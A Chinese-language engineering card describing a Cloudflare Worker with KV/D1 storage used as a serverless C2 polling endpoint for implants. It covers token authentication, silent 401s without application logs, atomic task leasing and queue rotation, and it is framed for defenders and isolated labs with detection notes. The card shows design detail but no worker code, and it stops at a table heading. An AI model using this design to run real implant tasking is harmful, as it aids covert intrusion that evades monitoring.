# Cloudflare Worker + KV/D1 轮询端点（R-C2X-123）
语言/运行时：JavaScript ES2022（Cloudflare Workers 模块语法 `export default { async fetch(req, env) }`；离线自检 `selftest.mjs` 用 Node.js 20+ ESM） ｜ 平台与架构：Cloudflare Workers 边缘运行时（V8 Isolate）、Workers KV 命名空间与 D1（SQLite）数据库；离线自检在 Node.js 20+ 本机内存运行，仅读取本地源码不监听端口 ｜ 依赖与版本：Node.js 20+（全局 `crypto.subtle`、Web `Request`/`Response`/`TextEncoder`/`TextDecoder`）、Wrangler 3.80+（`wrangler.toml` 解析、`deploy --dry-run`、`d1 migrations apply --local` 与 `dev --local`）；Worker 只用 Web Crypto 与 KV/D1 绑定，自检只用 Node 内置模块，无 npm 业务依赖 ｜ 前提与权限：Cloudflare 测试账号、自有测试域名与测试 Worker；已建 KV 命名空间 `TASKS` 与 D1 数据库 `DB` 并在 `wrangler.toml` 最小绑定；`<CHANNEL_TOKEN>` 用 `wrangler secret put` 写入；迁移先建表，测试后清空数据；仅限已授权隔离靶场 ｜ 动作：`wrangler.toml` 绑定 `TASKS` KV 与 `DB` D1；Worker 仅接受 `POST <URI_PREFIX>`，从 `Authorization: Bearer` 取令牌与 `env.CHANNEL_TOKEN` 做 SHA-256 摘要并常量时间比较，失败 401 空体且不落应用日志；校验 Content-Type、64 KiB 请求体上限与 `implant_id` 正则，解析 `{implant_id, result?}`，有结果先写 `results`；D1 分支用 `UPDATE ... RETURNING` 原子租约并以 `env.DB.batch` 提交结果与任务状态，KV 分支用 `env.TASKS.get("q:<IMPLANT_ID>", "json")` 轮转队列并 `put("r:<TASK_ID>", ..., { expirationTtl: <TASK_TTL> })`，无任务返回 204 空体与 `Cache-Control: no-store`；迁移 SQL 建 `tasks`、`results` 与索引；`wrangler deploy --dry-run` 与本地 `wrangler dev` 校验 ｜ 占位符：`<CLOUDFLARE_ACCOUNT_ID>`、`<KV_NAMESPACE_ID>`、`<D1_DATABASE_ID>`、`<URI_PREFIX>`、`<CHANNEL_TOKEN>`、`<IMPLANT_ID>`、`<TASK_TTL>`、`<LEASE_SEC>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-123，面向防守方、SOC/威胁狩猎人员与授权隔离靶场学习者，说明「以 Cloudflare Workers 为 HTTP 端点、以 KV 或 D1 为任务与结果存储」的无服务器双向轮询通道如何组织：植入体每周期向同一固定路径发一个 JSON `POST`，上行可附带上一任务的 `result`，下行返回一个新任务或 204 空体；服务端状态落在 Worker 外部的 KV 命名空间或 D1 数据库中，Worker 实例本身无状态、可随时在边缘 PoP 并行执行。理解这套结构的价值在于：它与自建 VPS C2 的「长连接 + 独立控制域名 + 固定服务端日志文件」模型不同，流量外观是到大型 CDN/云函数平台的常规 HTTPS 请求，真正的状态变化发生在账户内的 D1 SQL 与 KV 键值读写上，防守观测必须同时覆盖边缘 HTTP 日志、Workers 运行时指标和 KV/D1 数据面指标。

本卡包含四个可独立拼合的文件（均保存在同一实验目录，SQL 放入 `migrations/` 子目录）：

- `wrangler.toml`：Worker 元数据、测试路由、`[[kv_namespaces]]`（`binding = "TASKS"`）、`[[d1_databases]]`（`binding = "DB"`）与 `[vars]` 非敏感变量（`URI_PREFIX`、`BACKEND`、`LEASE_SEC`、`TASK_TTL`）。`<CHANNEL_TOKEN>` 绝不写入 `[vars]`。
- `migrations/0001_init.sql`：D1 迁移 SQL，建 `tasks`、`results` 两表与领取/结果查询索引；先用迁移建表再启动 Worker，测试结束后清空数据或删除测试库。
- `worker.js`：完整的 Workers 模块入口，内嵌 D1 与 KV 两条后端分支，用非敏感 `[vars]` 的 `BACKEND`（`"d1"` 或 `"kv"`）切换，便于同一套鉴权与校验代码对比两种存储后端的任务租约、结果持久化与观测特征。
- `selftest.mjs`：Node.js 20+ 离线自检脚本，只用 Node 内置模块与全局 Web API，在内存中实现带 TTL 和原子事务回滚的模拟 KV/D1 绑定，通过 `data:text/javascript;base64,...` 动态加载同目录真实的 `worker.js` 并断言全部正常与失败分支；不访问 Cloudflare API、不连外网、不监听端口。

边界与纪律：

- 只在自有 Cloudflare 测试账号、自有测试域（或 `workers.dev` 测试子域）和隔离靶场使用；示例中的 `lab.test` 是 RFC 2606 保留的 `.test` 域名，`<CLOUDFLARE_ACCOUNT_ID>`、`<KV_NAMESPACE_ID>`、`<D1_DATABASE_ID>` 均为占位符，卡片不含真实账号 ID、真实域名、公网 IP、令牌或密钥。
- Worker 与自检代码只把 `payload`/`result.output` 当作不透明数据读写存储，**不在 Worker 内执行任何命令、不调用外部回源 `fetch`、不连接第三方 Webhook**。本卡也不提供真实攻击载荷；`result` 只是客户端上报的 JSON 对象。
- 认证依赖单一共享 Bearer 令牌 `<CHANNEL_TOKEN>`：它能防止不知令牌的随意访问，但不是双向身份隔离——所有持有该令牌的客户端都能以任意合法 `implant_id` 读写结果或冒领任务。隔离靶场应配合 Cloudflare WAF/速率限制、仅测试用途的低配额套餐、自有测试域路由和试验后的凭据吊销。

配置注入、JSON Lines 日志字段与 D02 退出码/短码分类按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头 7 字段、代码单元分段与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释遵循 [写作规范](../../../../../项目文档/写作规范.md)。本卡请求体采用清单指定的 `{implant_id, result?}` JSON，不是 [协议与帧格式约定](../协议与帧格式约定.md)（D03）或 [server/API契约](../server/API契约.md)（D04）的完整信封；非 401 错误响应只借用 D02 第 5.2 节的 `rc`/`err`/`data` 三字段子集，HTTP 状态码与短码保持 D02 一对一映射。

证据状态：**文档核对**。代码与 SQL 按 R-C2X-123 需求行、Cloudflare Workers/KV/D1 公开 API 语义、D02 约定和 SQLite `UPDATE ... RETURNING` 语义静态编写与核对；写卡过程未在 Cloudflare 账号创建 KV/D1 资源、未执行 `wrangler deploy`/`wrangler dev`/`d1 migrations apply`，也未运行 `selftest.mjs`（卡内给出读者在 Node.js 20+ 环境可执行的验证方法与预期断言结果），因此不标为 `靶场实测`。

### 调用链关键约定与易错点

1. **模块入口与绑定分层**。Worker 采用 ES 模块形态 `export default { async fetch(req, env) { ... } }`，`wrangler.toml` 的 `main` 指向 `worker.js`。`env` 上的字段分三类：`[[kv_namespaces]]` 注入的 KV 命名空间绑定 `env.TASKS`（方法 `get`/`put`/`delete`），`[[d1_databases]]` 注入的 D1 绑定 `env.DB`（方法 `prepare`/`batch`/`exec`），`[vars]` 注入的非敏感字符串（`URI_PREFIX`、`BACKEND`、`LEASE_SEC`、`TASK_TTL`），以及 `wrangler secret put CHANNEL_TOKEN` 注入的机密字符串 `env.CHANNEL_TOKEN`。`wrangler.toml` 中 `id`/`database_id`/`account_id` 是部署时资源标识，Worker 运行代码**读不到也不需要读**它们；代码只通过 `env.TASKS` 和 `env.DB` 句柄访问已绑定的资源。这也是「绑定只含必要 KV/D1」原则的意义：Worker 不需要绑定账户下其他命名空间、R2、Queues 或 Durable Objects。
2. **secret 只走 `wrangler secret put`，绝不写 `[vars]` 或源码**。`[vars]` 的值以明文出现在 `wrangler.toml` 和 Cloudflare 控制台/部署配置 API 中，也会随配置导出；把 `<CHANNEL_TOKEN>` 放进 `[vars]` 会使其随配置文件和版本历史扩散。正确做法是部署后在临时实验目录执行 `wrangler secret put CHANNEL_TOKEN`（交互输入或通过管道从环境变量传入，不拼进命令行参数以防 shell 历史/进程列表暴露）。本地 `wrangler dev --local` 不读取远端 secret，它从当前目录未入库的 `.dev.vars` 读取 `CHANNEL_TOKEN=<测试值>`；`selftest.mjs` 则通过 `CSKF_CHANNEL_TOKEN` 环境变量注入（未设置时使用仅离线内存自检用的合成测试令牌 `lab-channel-token-0123456789`，该默认值绝不能用于任何已部署 Worker）。
3. **`POST <URI_PREFIX>` 用精确路径匹配而非 `startsWith`**。`new URL(req.url).pathname` 已由 WHATWG URL 规范化折叠 `.`/`..` 段并保留百分号编码，代码要求 `req.method === "POST"` 且 `url.pathname === cfg.uriPrefix` 严格相等。非 POST 方法（GET/HEAD/OPTIONS/PUT 等）或路径多一层/少一层（如 `/api/v1/`、`/api/v1/extra`、`/api/v10`）一律返回 **404** JSON 错误体（`Cache-Control: no-store`），错误字段为 `E_NOT_FOUND`（`rc=1`）。这样既不暴露端点存在性，也不出现 D02 第 5.2 节中 `405` 与 `E_ARG`（固定映射 400）冲突的问题。`URI_PREFIX` 只允许以单个 `/` 开头、字符集 `[A-Za-z0-9._~/-]`、无连续 `//`，默认 `/api/v1`。
4. **鉴权顺序、401 空体与「不落日志」的准确含义**。校验顺序固定为：绑定校验（失败闭锁 503）→ 方法与路径（404）→ `Authorization: Bearer` 鉴权（401）→ Content-Type（400 `E_TYPE`）→ 64 KiB 请求体上限（413 `E_FRAME`）→ JSON 与字段（400 `E_JSON`/`E_ARG`）→ 存储分支。把鉴权放在请求体读取和任何存储访问之前，可保证无效令牌请求**零 D1 查询、零 KV 读写、零请求体解析**。鉴权失败（头缺失、非 `Bearer <非空串>`、摘要不一致）直接 `return new Response(null, { status: 401, headers: { "Cache-Control": "no-store", "WWW-Authenticate": "Bearer" } })`，**不调用任何 `console.log/warn/error`，也不写自产 JSONL 事件**。注意这指的是「Worker 应用自产日志不落」，**Cloudflare 平台侧边缘 HTTP 日志、Workers Analytics 请求量与状态码统计、Logpush `workers-trace-events`（若启用）仍会记录该请求与 401 状态**；防守方不能因 Worker 代码里没写日志就认为平台上无迹可寻（详见「对应检测观测」）。
5. **SHA-256 摘要 + 常量时间比较的实现与 V8 边界**。代码对请求头取出的令牌与 `env.CHANNEL_TOKEN` 分别做 `crypto.subtle.digest("SHA-256", ...)`，再用 `constantTimeEqual32` 对两个固定 32 字节的 `Uint8Array` 做 XOR 累积（`diff |= a[i] ^ b[i]`，循环 32 次，不在首个不同字节处 `break`），最后判断 `diff === 0`。先哈希再比较有两个作用：两边长度恒为 32 字节，避免直接比较字符串时泄漏令牌长度；比较循环次数固定，不随匹配前缀长短变化。同时函数内用 `Promise.all` 并行计算两个摘要，避免先算请求摘要再决定是否算环境摘要的分支差异。**易错边界**：V8 的 JIT 优化与 JavaScript 内存模型不像原生 C `CRYPTO_memcmp` 那样提供严格的常量时间机器码保证，这里是 Workers 环境下的尽力而为常量时间写法，真正的防线仍是高熵随机令牌（建议 `openssl rand -hex 32` 生成 64 字符十六进制值）、定期轮换与边缘限速。日志与响应永远不打印令牌原文或摘要原文。
6. **Content-Type 与 64 KiB 请求体双重限长**。`Content-Type` 允许 `application/json` 带参数（如 `application/json; charset=utf-8`），实现取 `;` 前媒体类型去空格转小写比较；`text/plain`、`application/octet-stream`、缺失头一律 400 `E_TYPE`（`rc=3`）。64 KiB（`65536` 字节）限制做两层检查：先看 `Content-Length` 头（纯数字且 `>65536` 立即 413 拒绝，不读流）；再逐块读取 `req.body.getReader()`，累计 `Uint8Array.byteLength`（不是字符数，UTF-8 中文按多字节计），一旦累计超过 `65536` 立即 `reader.cancel()` 并返回 413 `E_FRAME`（`rc=3`）。这样即使客户端不发送 `Content-Length`（如 `Transfer-Encoding: chunked`）或虚报长度，Worker 也不会把超大请求体整块读进内存。读取完成后用 `TextDecoder("utf-8", { fatal: true })` 解码，非法 UTF-8 序列抛错归 400 `E_JSON`。
7. **JSON 字段校验与 `result` 结构**。D02 对 `E_JSON` 的约定包括空请求体、BOM、非 UTF-8、语法错误与顶层非对象（数组、`null`、数字均属此类），统一回 HTTP 400、`rc=3`。业务字段中：`implant_id` 必须匹配 `^[A-Za-z0-9][A-Za-z0-9_-]{7,63}$`（8–64 字符，首字符字母或数字，不含 `:`、`.`、`/`、空白与控制字符）——这既避免 KV 键前缀 `q:` 后的标识混入分隔符造成键空间混淆（KV 键上限 512 字节，本卡最长 66 字节），也避免日志与审计字段出现换行注入；不合法返回 400 `E_ARG`（`rc=1`），日志 `msg` 用固定文案不回显非法原串。可选 `result` 若存在必须是普通对象：`task_id` 为 16 位小写十六进制（`/^[0-9a-f]{16}$/`，与 D02 任务 ID 格式一致，用来拼 `r:<TASK_ID>` 或定位 D1 行），`output` 为字符串（长度自然受 64 KiB 总包体约束），可选 `rc` 为 `0`–`4` 整数。顶层多余字段忽略，响应只由校验后的 `implant_id` 与 `result` 决定。注意原生 `JSON.parse` 对重复键取最后一个值，客户端应发送无重复键的规范 JSON。
8. **「有结果先写 `results`」与 `env.DB.batch` 的统一事务**。D1 分支把一次请求要写的 SQL 组装进同一个数组交给**一次** `env.DB.batch(stmts)`：第 1 条（有 `result` 时）是 `INSERT INTO results ... ON CONFLICT(task_id) DO UPDATE ...` 把结果落库（重复回传同一 `task_id` 时覆盖更新而非主键冲突报错）；第 2 条（有 `result` 时）是 `UPDATE tasks SET status='done', lease_until=NULL WHERE id=? AND implant_id=? AND status='leased'` 把已领取任务标记完成（只动 `leased` 行，避免陈旧结果误改新租约）；最后一条始终是租约 SQL。`env.DB.batch` 在 D1 侧按序在同一事务内执行所有语句，任一语句失败则整批回滚——因此结果写入与任务状态更新不会出现「状态改了但结果丢了」，且「先写结果」在数组顺序与事务提交顺序上同时成立。当没有 `result` 时数组只有租约这一条语句，仍走 `env.DB.batch`，保持 D1 调用形态统一。
9. **原子租约 SQL 的语义、单位与边界**。租约语句严格按清单写为 `UPDATE tasks SET status='leased', lease_until=? WHERE id=(SELECT id FROM tasks WHERE implant_id=? AND status='pending' ORDER BY created_at LIMIT 1) RETURNING id,payload`（代码中相邻字符串拼接为一个空格分隔的 SQL，字面完全一致）。子查询按 `created_at`（Unix epoch **毫秒**整数）升序取该 `implant_id` 最早的一条 `pending` 任务，外层 `UPDATE` 把它改为 `leased` 并写 `lease_until = Date.now() + leaseSec * 1000`（毫秒整数，`Number.isSafeInteger` 范围内），`RETURNING` 返回 `{ id, payload }`。单条 `UPDATE` 在 SQLite/D1 单主写入模型下原子执行，两个并发 Worker 请求不会领到同一行；若写成先 `SELECT` 再分开 `UPDATE`，并发请求就会重复领取。`batch` 返回数组中每条语句对应一个结果对象，租约结果在最后一项 `batchOut[batchOut.length - 1].results` 中，取 `rows[0]`；`rows` 为空即无待领任务，返回 204。注意 `WHERE status='pending'` 不会自动回收租约已过期的 `leased` 行——客户端领走后崩溃或超时，该行停在 `leased` 直到操作者用索引 `idx_tasks_status_lease` 查出过期行并重置为 `pending`（清单 SQL 刻意保持简单的 `pending` 过滤，本卡不私自改写该谓词，回收口径见「清理与回滚」与「预期行为」）。
10. **KV 分支的键约定、轮转与 TTL**。队列存在键 `"q:" + implant_id`（对应清单 `env.TASKS.get("q:<IMPLANT_ID>", "json")`，`<IMPLANT_ID>` 代表本次请求校验后的 `implant_id`），值为 JSON 数组，元素形如 `{"id":"0f1e2d3c4b5a6978","payload":"..."}`。每轮流程为：若有 `result` 先执行 `env.TASKS.put("r:" + result.task_id, JSON.stringify(result), { expirationTtl: cfg.taskTtl })` 写结果键（`<TASK_ID>` 为 16 位十六进制，`expirationTtl` 对应 `<TASK_TTL>`）；再 `get` 队列数组，剔除本次已完成 `task_id` 的元素并过滤非法元素；若数组非空，取出队首 `shift()` 再放回队尾 `push(head)` 实现**轮转**（round-robin：A、B 两任务按 A→B→A 交替出现，而不像一次性弹出那样取完即丢，给未完成消费的任务再次轮询到的机会），随后 `put` 回写 `"q:..."` 数组并返回队首副本 `{id, payload}`；若数组为空，仅在原有键或刚处理了结果时写回 `"[]"` 清理，并返回 204。
11. **KV 的 `expirationTtl` 下限、键 TTL 差异与最终一致/单消费者限制**。Cloudflare KV 的 `expirationTtl` 单位是秒且**最小允许 60 秒**，小于 60 会让 `put` 报错，因此 `validateEnv` 强制 `60 <= taskTtl <= 2592000`（60 秒–30 天，默认 86400）。两个关键运维差异：① `r:<TASK_ID>` 结果键带 `<TASK_TTL>` 到期自动删除，而轮转队列键 `q:<IMPLANT_ID>` 的 `put` **不设 `expirationTtl`**，会永久保留直到被覆盖或删除——清理时必须显式删 `q:` 前缀键；② KV 是**最终一致**且 `get` 默认带边缘缓存（官方默认 `cacheTtl` 为 60 秒量级），写入后边缘缓存窗口与跨 PoP 传播窗口内，其他位置或紧随其后的读可能拿到旧的队列数组，刚写入的 `r:` 结果也不保证立即可在其他边缘节点读到。**因此 KV 分支只适合单消费者（同一 `implant_id` 同一时刻只有一个活跃客户端轮询）的隔离教学**：两个并发消费者同时 `get` 到同一快照 `[A,B]`，各自轮转后 `put` 回写会互相覆盖（丢失更新 lost update），导致重复下发同一任务或覆盖对方刚写回的队列顺序；结果键写入若与队列剔除并发交错，也可能出现任务已完成却被旧快照写回。需要多消费者强一致租约时必须选 D1 分支（或 Durable Objects，不在本卡范围）。
12. **响应缓存头与错误脱敏**。所有响应——200 JSON 任务、204 空体、401、400、404、413、503——都带 `Cache-Control: no-store`，防止 CDN 边缘缓存或浏览器/代理缓存把某个客户端的任务或错误响应用于后续请求（C2 响应若被缓存交叉投递会造成任务串台）。204 与 401 的响应体严格为 `null`（0 字节），204 不带 `Content-Type`。D1/KV 抛出的异常只在 `catch` 中提取 `err.name`（如 `Error`/`TypeError`）拼入日志 `err` 字段（形如 `E_INTERNAL: backend Error`），**绝不把异常 `message`（可能含 SQL 片段、绑定参数、键名）或堆栈返回给客户端或写入详细日志**；对客户端只回统一 503 JSON `{rc:2, err:"E_INTERNAL", data:"backend unavailable"}` 和 `Retry-After: 5`。Worker 内**没有任何出站 `fetch()` 回源调用**，因此正常情况下 Worker 的「子请求」只来自 KV/D1 绑定调用，而不是 Worker 主动连外部回源站。

## 配置、占位符与日志

占位符只列本卡用到的项。表中前 8 个为 R-C2X-123 清单指定占位符，最后 2 个 `<CONFIG_FILE>` 与 `<LOG_LEVEL>` 为 D02 第 2.4 节原有项，用于离线自检 `selftest.mjs` 的配置文件入口与日志级别过滤。`<URI_PREFIX>`、`<IMPLANT_ID>`、`<TASK_TTL>`、`<LEASE_SEC>` 在 Worker 侧经 `wrangler.toml` `[vars]` 注入（变量名大写），在自检侧按 D02 第 2.1 节「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 默认值」合并；`<CLOUDFLARE_ACCOUNT_ID>`、`<KV_NAMESPACE_ID>`、`<D1_DATABASE_ID>` 只用于替换 `wrangler.toml` 模板中的部署资源标识，不进入 Worker 源码；`<CHANNEL_TOKEN>` 是 secret，Worker 侧只由 `wrangler secret put`（本地 `dev` 用未提交的 `.dev.vars`）注入，自检侧只从 `CSKF_CHANNEL_TOKEN` 环境变量读取（缺省用内置合成测试值），不提供命令行参数。上述清单专有占位符跨卡复用前应由维护者登记到 D02 第 2 节并同步 D18，本卡不修改公共文件。

| 占位符 | 类型与默认值 | Worker 绑定 / JSON 字段 / 环境变量 / 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- |
| `<CLOUDFLARE_ACCOUNT_ID>` | string（32 位小写十六进制），无默认，必填替换 | `wrangler.toml` 顶层 `account_id`（仅模板替换） | Cloudflare 测试账号 ID；在控制台账户主页或 URL 中查看；不写进 `worker.js`，测试结束撤销临时 API Token 或清理测试资源 |
| `<KV_NAMESPACE_ID>` | string（32 位十六进制），无默认，必填替换 | `wrangler.toml` `[[kv_namespaces]].id` | 预先创建的测试 KV 命名空间 ID（绑定名为 `TASKS`）；本地 `wrangler dev --local` 用本地模拟 KV，不读写远端该 ID |
| `<D1_DATABASE_ID>` | string（UUID，形如 `xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx`），无默认，必填替换 | `wrangler.toml` `[[d1_databases]].database_id` | 测试 D1 数据库 ID（绑定名 `DB`、`database_name = "cskf-lab-worker-kv-d1"`）；迁移通过 `wrangler d1 migrations apply DB --local` 或自有测试库执行 |
| `<URI_PREFIX>` | string，默认 `/api/v1`；以 `/` 开头，仅 `[A-Za-z0-9._~/-]`，1–256 字符，无 `//`、`?`、`#` | `[vars]` `URI_PREFIX` / JSON `uri_prefix` / `CSKF_URI_PREFIX` / `--uri-prefix` | Worker 唯一接受的精确请求路径 `POST <URI_PREFIX>`；自检用同一值构造 `Request` URL |
| `<CHANNEL_TOKEN>`（secret） | secret，无公开默认；16–256 字符，仅 `[A-Za-z0-9._~-]`；Worker 部署值必填 | Worker `env.CHANNEL_TOKEN`（`wrangler secret put CHANNEL_TOKEN`；本地 `.dev.vars`）/ JSON `channel_token`（可留空）/ `CSKF_CHANNEL_TOKEN` / **无命令行参数** | Bearer 令牌原文，存于 Worker secret；源码与 `[vars]` 不含它；日志只写 `token_set=true` 或 `***`，不写原文与摘要；测试后 `wrangler secret delete CHANNEL_TOKEN` 或删除 Worker |
| `<IMPLANT_ID>` | string，默认 `lab-implant-01`；匹配 `^[A-Za-z0-9][A-Za-z0-9_-]{7,63}$` | 请求 JSON `implant_id` / JSON `implant_id`（自检种子）/ `CSKF_IMPLANT_ID` / `--implant-id` | 客户端标识：在 Worker 中取自请求体并拼成 KV 键 `"q:<IMPLANT_ID>"` 或 D1 `WHERE implant_id=?`；在自检与播种示例中作为测试客户端 ID |
| `<TASK_TTL>` | uint32 秒，默认 `86400`；范围 60–2592000 | `[vars]` `TASK_TTL`（字符串）/ JSON `task_ttl` / `CSKF_TASK_TTL` / `--task-ttl` | KV `put("r:<TASK_ID>", ..., { expirationTtl: <TASK_TTL> })` 的结果保留秒数；KV 强制最小 60 秒；**不影响 `q:` 队列键**（队列键无 TTL），也不影响 D1 行 |
| `<LEASE_SEC>` | uint32 秒，默认 `60`；范围 1–3600 | `[vars]` `LEASE_SEC`（字符串）/ JSON `lease_sec` / `CSKF_LEASE_SEC` / `--lease-sec` | D1 租约时长，换算为 `lease_until = now_ms + lease_sec * 1000`；语义对应 D02 `<LEASE_SECONDS>`，本卡按清单用名 `<LEASE_SEC>` |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认 | —（入口，不在 JSON 内）/ `CSKF_CONFIG` / `--config` | 仅 `selftest.mjs` 读取的 JSON 配置路径；≤1 MiB、UTF-8 无 BOM、顶层对象；显式指定不存在退出 1，默认路径不存在跳过文件层 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | JSON `log_level` / `CSKF_LOG_LEVEL` / `--log-level` | 仅 `selftest.mjs` 的 `stderr` 日志过滤阈值；Worker 的 `console.log` 由边缘 Workers Logs 采集，不受该自检参数控制 |

`selftest.mjs` 自有程序选项：`--selftest`（显式自检模式，与不带模式参数的默认行为相同，跑完全部 D1/KV/配置断言）、`--backend d1|kv`（标签与默认后端提示，自检始终分别跑通 D1 和 KV 两套内存后端）、`--help`（打印用法退出 0）。本卡 Worker 侧 `[vars]` 还含非敏感开关 `BACKEND`（`"d1"` 默认，或 `"kv"`），它不是 D02 占位符，用于选择存储分支。

隔离靶场 `cskf.json` 示例（供 `selftest.mjs` 使用；合法 JSON，无注释与尾随逗号，可用 `jq -e . cskf.json >/dev/null` 校验；`channel_token` 留空表示不在文件提供）：

```json
{
  "uri_prefix": "/api/v1",
  "implant_id": "lab-implant-01",
  "task_ttl": 86400,
  "lease_sec": 60,
  "channel_token": "",
  "backend": "d1",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录供离线自检读取；`channel_token` 留空时由 `CSKF_CHANNEL_TOKEN` 环境变量或自检内置合成值 `lab-channel-token-0123456789` 补齐；JSON 中 `task_ttl`、`lease_sec` 写整数，环境变量与 `[vars]` 中对应值为十进制字符串；测试后删除该文件，不提交入库。
检测/噪声：读取本地配置只产生本机文件读访问，不产生 Worker 请求、KV/D1 操作或网络流量；`config.loaded` 只记录前缀、测试 `implant_id`、`task_ttl`、`lease_sec`、`log_level` 与 `channel_token=***`，不打印令牌原文或摘要。

日志分两层口径：
- **Worker 侧 `console.log` 单行 JSON**：固定字段按 D02 第 4.1 节——`ts`（`new Date().toISOString()`，UTC 毫秒带 `Z`）、`level`（`INFO`/`WARN`/`ERROR`）、`component`（固定 `"cfwkvd1"`）、`event`、`session_id`（固定 `""`）、`task_id`（符合 16 位小写十六进制时填写，否则 `""`）、`rc`（0–4 分类值）、`msg`（单行 ≤256 字符，中文/英文短句，不含换行）；可选固定字段 `err`、`bytes`、`duration_ms`。**本卡声明的扩展字段**只有 3 个：`backend`（`"d1"` 或 `"kv"`）、`status`（本次 HTTP 响应状态码整数）、`kv_ops`（本次请求发起的 KV `get`/`put` 次数，D1 分支不输出该字段）。事件名集合：`worker.config_invalid`、`request.rejected`、`result.stored`、`task.leased`、`poll.empty`、`worker.backend_error`。**401 鉴权失败不产生上述任何 `console` 日志**（404 路径/方法拒绝与 400/413 校验失败会记 `request.rejected`）。Worker 日志里不写 `Authorization` 头、Cookie、令牌/摘要、`result.output` 正文或完整 `payload`（只记 `bytes` 字节数）。
- **自检侧 `stderr` JSON Lines**：组件固定 `"cfkvcheck"`，字段严格按 D02 第 4.1 节不新增扩展字段（`task_id` 在相关断言上下文中填 16 位十六进制，否则 `""`）；事件名：`config.loaded`、`config.default_missing`（WARN）、`selftest.begin`、`selftest.d1_ok`、`selftest.kv_ok`、`selftest.config_ok`、`selftest.ok`、`fatal`。自检运行时把 Worker 的 `console.*` 临时捕获到数组供断言（验证 401 零日志），自检结束后恢复并把汇总日志写到 `stderr`。

一条虚构的日志示例（时间戳、字节数与耗时为示意值，不是实测输出；可用 `jq -c .` 逐行校验；注意其中没有任何 401 对应的应用日志行）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"cfkvcheck","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"uri_prefix=/api/v1 implant=lab-implant-01 task_ttl=86400 lease_sec=60 log_level=INFO channel_token=***"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"cfkvcheck","event":"selftest.begin","session_id":"","task_id":"","rc":0,"msg":"offline worker KV/D1 self-check begin (in-memory mocks, no network)"}
{"ts":"2026-12-23T08:00:01.200Z","level":"INFO","component":"cfwkvd1","event":"result.stored","session_id":"","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result persisted for implant lab-implant-01","bytes":96,"backend":"d1","status":200}
{"ts":"2026-12-23T08:00:01.202Z","level":"INFO","component":"cfwkvd1","event":"task.leased","session_id":"","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task leased id=0f1e2d3c4b5a6978","backend":"d1","status":200,"duration_ms":6}
{"ts":"2026-12-23T08:00:01.205Z","level":"INFO","component":"cfwkvd1","event":"poll.empty","session_id":"","task_id":"","rc":0,"msg":"no pending task for implant lab-implant-01","backend":"kv","status":204,"kv_ops":2}
{"ts":"2026-12-23T08:00:01.900Z","level":"INFO","component":"cfkvcheck","event":"selftest.ok","session_id":"","task_id":"","rc":0,"msg":"all offline worker KV/D1 self-checks passed"}
```
条件：仅在已授权隔离靶场查看自检 `stderr` 或开启 Workers Logs 后的控制台/Logpush 记录；自检 `stderr` 重定向到仅当前用户可读写的临时文件，用完删除；Worker 日志若开启 Logpush/Workers Logs 留存会按平台配额计费或占用日志额度。
检测/噪声：以上 JSONL 中 `cfkvcheck` 行是本地自检脚本自产记录，`cfwkvd1` 行是 Worker 代码主动写出的业务日志；二者都不是 Cloudflare 平台边缘访问日志。真实攻击者部署 Worker 时可能完全删除 `cfwkvd1` 的 `console.log`，此时防守方仍能依赖 Cloudflare 平台侧 Analytics、Logpush（边缘 HTTP 请求与 Workers Trace Events）与 KV/D1 指标。

HTTP 响应状态与错误短码映射（Worker 运行时无进程退出码，按下表返回 HTTP 状态与日志 `rc`）：

| HTTP 状态 | 响应体与关键响应头 | D02 `rc` | 短码 `err` | 是否写 Worker `console` 日志 | 触发条件 |
| --- | --- | --- | --- | --- | --- |
| 200 | JSON `{"id":"<16hex>","payload":"..."}`；`Content-Type: application/json; charset=utf-8`、`Cache-Control: no-store` | 0 | `E_OK` | 是（`task.leased`，若有结果另记 `result.stored`） | 鉴权通过且租到/取到一个任务 |
| 204 | 空体（0 字节）；`Cache-Control: no-store`（无 `Content-Type`） | 0 | `E_OK` | 是（`poll.empty`） | 鉴权通过但 D1 无 `pending` 任务或 KV 队列已空 |
| 401 | 空体（0 字节）；`Cache-Control: no-store`、`WWW-Authenticate: Bearer` | 4（仅平台状态码可见） | `E_AUTH`（仅作内部分类，不进响应体） | **否（严格不落应用日志）** | `Authorization` 缺失、非 `Bearer <非空串>` 或令牌 SHA-256 摘要比较不一致 |
| 400 | `{"rc":...,"err":...,"data":"..."}`；`Cache-Control: no-store` | 1 或 3 | `E_TYPE`（非 JSON 媒体类型，`rc=3`）、`E_JSON`（空体/BOM/非 UTF-8/坏 JSON/顶层非对象，`rc=3`）、`E_ARG`（`implant_id` 或 `result` 格式不符，`rc=1`） | 是（`request.rejected`） | 鉴权通过后请求头或请求体不合规 |
| 404 | `{"rc":1,"err":"E_NOT_FOUND","data":"not found"}`；`Cache-Control: no-store` | 1 | `E_NOT_FOUND` | 是（`request.rejected`） | 路径不等于 `<URI_PREFIX>` 或方法不是 `POST` |
| 413 | `{"rc":3,"err":"E_FRAME","data":"..."}`；`Cache-Control: no-store` | 3 | `E_FRAME` | 是（WARN 级 `request.rejected`） | `Content-Length` 或实际流式累计字节数超过 65536 |
| 503 | `{"rc":2,"err":"E_INTERNAL","data":"..."}`；`Cache-Control: no-store`、`Retry-After: 5` | 2 | `E_INTERNAL` | 是（ERROR `worker.config_invalid` 或 `worker.backend_error`） | 环境绑定/变量非法失败闭锁；D1 `batch` 或 KV `get`/`put` 抛异常（含 KV TTL 配置错误导致的失败） |

退出码表（约束 `selftest.mjs`、`node --check` 与 `wrangler` 命令执行后的进程退出行为；D1/KV 的 SQL/键值失败在 Worker 内体现为上表的 503 与 `rc=2`，不会令边缘 Worker 产生进程退出码）：

